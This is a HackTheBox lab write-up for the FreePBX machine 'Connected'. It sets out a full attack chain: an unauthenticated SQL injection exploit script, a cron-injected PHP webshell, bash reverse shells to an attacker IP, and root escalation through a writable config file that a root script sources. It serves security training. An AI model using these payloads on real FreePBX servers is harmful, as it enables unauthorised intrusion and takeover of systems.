# HTB Writeup — Connected (FreePBX)

- **IP:** `10.129.16.143`
- **Hostname:** `connected.htb`
- **OS:** Linux (CentOS)
- **Difficulty:** Medium

---

## Table of Contents

1. [Enumeration](#1-enumeration)
2. [Web Application Recon](#2-web-application-recon)
3. [Unauthenticated SQL Injection](#3-unauthenticated-sql-injection)
4. [Remote Code Execution via Cron Job Injection](#4-remote-code-execution-via-cron-job-injection)
5. [Reverse Shell as Asterisk](#5-reverse-shell-as-asterisk)
6. [User Flag](#6-user-flag)
7. [Privilege Escalation via Incron & Writable Config](#7-privilege-escalation-via-incron--writable-config)
8. [Root Flag](#8-root-flag)

---

## 1. Enumeration

### Nmap Scan

```bash
nmap -T5 --open 10.129.16.143
nmap -sV -sC -p 22,80,443 10.129.16.143
```

**Results:**

```
PORT    STATE SERVICE  VERSION
22/tcp  open  ssh      OpenSSH
80/tcp  open  http     Apache httpd 2.4.6 (CentOS)
443/tcp open  https    Apache httpd 2.4.6 (CentOS) PHP/7.4.16
```

### Virtual Host Discovery

The HTTP service redirects to `http://connected.htb/`. Add to `/etc/hosts`:

```bash
echo "10.129.16.143 connected.htb" | sudo tee -a /etc/hosts
```

---

## 2. Web Application Recon

Browsing to `http://connected.htb` reveals a FreePBX installation.

**Version identified:** FreePBX 16.0.40.7

Research reveals **CVE-2025-57819** — an unauthenticated SQL injection vulnerability in the Endpoint Manager component.

---

## 3. Unauthenticated SQL Injection

### Vulnerability Discovery

The injection point exists in the `brand` parameter of the Endpoint Manager AJAX endpoint.

Test for error-based injection:

```bash
curl -ik "https://connected.htb/admin/ajax.php?module=FreePBX\\modules\\endpoint\\ajax&command=model&template=x&model=model&brand=x'+AND+EXTRACTVALUE(1,CONCAT('~',(SELECT USER()),'~'))--+"
```

**Response confirms vulnerability:**

```json
{"error":{"type":"Exception","message":"SQLSTATE[HY000]: General error: 1105 XPATH syntax error: '~freepbxuser@localhost~'","file":"...","line":123}}
```

Database user: `freepbxuser@localhost`

---

## 4. Remote Code Execution via Cron Job Injection

### Exploitation Strategy

FreePBX stores scheduled tasks in the `cron_jobs` database table. By injecting a malicious cron job entry, we can achieve arbitrary command execution.

### SQL Injection Payload

```sql
INSERT INTO cron_jobs (modulename,jobname,command,class,schedule,max_runtime,enabled,execution_order) 
VALUES ('sysadmin','wt-shell3','echo "PD9waHAgc3lzdGVtKCRfR0VUWydjbWQnXSk7ID8+Cg=="|base64 -d >/var/www/html/wt-shell3.php',NULL,'* * * * *',30,1,1)
```

The base64 string decodes to a simple PHP webshell:

```php
<?php system($_GET['cmd']); ?>
```

### Python Exploit Script

```python
#!/usr/bin/env python3
import requests
import urllib3
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

url = "https://10.129.16.143/admin/ajax.php"
headers = {"Referer": "https://10.129.16.143/admin/config.php"}

params = {
    "module": "FreePBX\\modules\\endpoint\\ajax",
    "command": "model",
    "template": "x",
    "model": "model",
    "brand": "x');INSERT INTO cron_jobs (modulename,jobname,command,class,schedule,max_runtime,enabled,execution_order) VALUES ('sysadmin','wt-shell3','echo \"PD9waHAgc3lzdGVtKCRfR0VUWydjbWQnXSk7ID8+Cg==\"|base64 -d >/var/www/html/wt-shell3.php',NULL,'* * * * *',30,1,1)-- "
}

requests.get(url, params=params, headers=headers, verify=False)
print("[*] Cron job inserted. Waiting 60 seconds...")
```

After execution, the cron job writes the webshell to the web root.

---

## 5. Reverse Shell as Asterisk

### Webshell Verification

```bash
curl -k "https://connected.htb/wt-shell3.php?cmd=id"
```

**Output:**

```
uid=999(asterisk) gid=1000(asterisk) groups=1000(asterisk)
```

### Obtaining Interactive Shell

Start listener on Kali:

```bash
nc -lvnp 4444
```

Trigger reverse shell via webshell:

```bash
curl -k "https://connected.htb/wt-shell3.php?cmd=bash -c 'bash -i >& /dev/tcp/10.10.15.200/4444 0>&1'"
```

**Shell received:**

```
connect to [10.10.15.200] from [10.129.16.143] 51462
uid=999(asterisk) gid=1000(asterisk) groups=1000(asterisk)
```

---

## 6. User Flag

```bash
cat /home/asterisk/user.txt
```

---

## 7. Privilege Escalation via Incron & Writable Config

### Enumeration

Search for writable files in `/etc`:

```bash
find /etc -writable -type f 2>/dev/null | grep -v "/etc/wanpipe\|/etc/asterisk\|/etc/schmooze"
```

**Result:**

```
/etc/dahdi/init.conf
```

### Incron Discovery

```bash
cat /etc/incron.d/sysadmin
```

**Output:**

```
/var/spool/asterisk/sysadmin/dahdi_restart IN_CLOSE_WRITE /usr/sbin/sysadmin_dahdi_restart
```

Incron monitors file writes in `/var/spool/asterisk/sysadmin/` and executes `/usr/sbin/sysadmin_dahdi_restart` as root.

### Root Script Analysis

```bash
cat /usr/sbin/sysadmin_dahdi_restart
```

The script sources `/etc/dahdi/init.conf`, which we can write to.

### Privilege Escalation Exploit

**Step 1 — Start listener on Kali:**

```bash
nc -lvnp 4445
```

**Step 2 — Append reverse shell to writable config:**

```bash
echo 'bash -c "bash -i >& /dev/tcp/10.10.15.200/4445 0>&1"' >> /etc/dahdi/init.conf
```

**Step 3 — Trigger incron event:**

```bash
echo "restart" > /var/spool/asterisk/sysadmin/dahdi_restart
```

**Step 4 — Root shell received:**

```
connect to [10.10.15.200] from [10.129.16.143] 51463
[root@connected /]# id
uid=0(root) gid=0(root) groups=0(root)
```

---

## 8. Root Flag

```bash
cat /root/root.txt
```

---

## Attack Chain Summary

```
Nmap scan → ports 22, 80, 443
        ↓
FreePBX 16.0.40.7 on connected.htb
        ↓
CVE-2025-57819 (Unauthenticated SQL Injection in Endpoint Manager)
→ Extract database user: freepbxuser@localhost
        ↓
SQL Injection → INSERT malicious cron_job entry
→ Cron writes PHP webshell to /var/www/html/wt-shell3.php
        ↓
Webshell RCE → Reverse shell as asterisk (uid=999)
        ↓
Enumeration: find /etc -writable → /etc/dahdi/init.conf
        ↓
Incron discovery: /etc/incron.d/sysadmin monitors /var/spool/asterisk/sysadmin/
→ /usr/sbin/sysadmin_dahdi_restart sources /etc/dahdi/init.conf
        ↓
Append reverse shell payload to /etc/dahdi/init.conf
→ Trigger incron via /var/spool/asterisk/sysadmin/dahdi_restart
→ Root script executes → Reverse shell as root
        ↓
Root flag captured
```

---

## Key Takeaways

| Phase | Technique |
|---|---|
| Initial Access | Unauthenticated SQL Injection (CVE-2025-57819) |
| Persistence | Cron job injection |
| RCE | PHP webshell written via cron |
| Privilege Escalation | Writable config sourced by root-incron script |
| Root Access | Incron file monitor trigger |

---

*Writeup completed in accordance with HackTheBox guidelines.*
